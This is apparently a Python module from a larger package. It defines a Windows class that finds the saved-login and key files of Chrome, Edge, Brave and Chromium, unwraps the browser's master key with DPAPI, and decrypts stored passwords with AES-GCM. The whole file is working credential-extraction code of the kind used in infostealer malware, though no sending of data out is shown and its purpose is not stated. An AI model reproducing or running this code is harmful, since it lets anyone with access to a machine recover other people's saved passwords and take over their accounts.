import base64
import json
import os
from typing import Optional, Tuple, cast

from Crypto.Cipher import AES

from .base import BaseBrowserExtractor


class WindowsBrowserExtractor(BaseBrowserExtractor):
    """
    Windows specific implementation leveraging win32crypt and DPAPI.
    """

    BROWSER_PATHS = {
        "Chrome": ("Google", "Chrome"),
        "Edge": ("Microsoft", "Edge"),
        "Brave": ("BraveSoftware", "Brave-Browser"),
        "Chromium": ("Chromium", ""),
    }

    def __init__(self) -> None:
        super().__init__()
        self._path_constants: str = os.path.join(
            os.environ.get("USERPROFILE", ""),
            "AppData",
            "Local",
            "%s",
            "%s",
            "User Data",
            "%s",
        )

    def get_local_path(self, browser: str) -> Optional[Tuple[str, str]]:
        if browser not in self.BROWSER_PATHS:
            return None

        vendor, name = self.BROWSER_PATHS[browser]
        relative_path = os.path.join("default", "Login Data")

        local_state_path = self._path_constants % (vendor, name, "Local State")
        login_data_path = self._path_constants % (vendor, name, relative_path)

        return local_state_path, login_data_path

    def get_encryption_key(self, local_state_path: str) -> bytes:
        try:
            import win32crypt  # type: ignore
        except ImportError:
            return b""

        try:
            with open(local_state_path, "r", encoding="utf-8") as file:
                state_data = json.loads(file.read())

            encoded_key = str(state_data.get("os_crypt", {}).get("encrypted_key", ""))
            key = base64.b64decode(encoded_key)[5:]
            return cast(
                bytes, win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
            )
        except Exception:
            return b""

    def decrypt_password(self, encrypted_password: bytes, key: bytes) -> str:
        try:
            iv = encrypted_password[3:15]
            password_payload = encrypted_password[15:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            return cipher.decrypt(password_payload)[:-16].decode()
        except Exception:
            try:
                import win32crypt  # type: ignore

                decrypted = win32crypt.CryptUnprotectData(
                    encrypted_password, None, None, None, 0
                )[1]
                return str(decrypted)
            except Exception:
                return ""
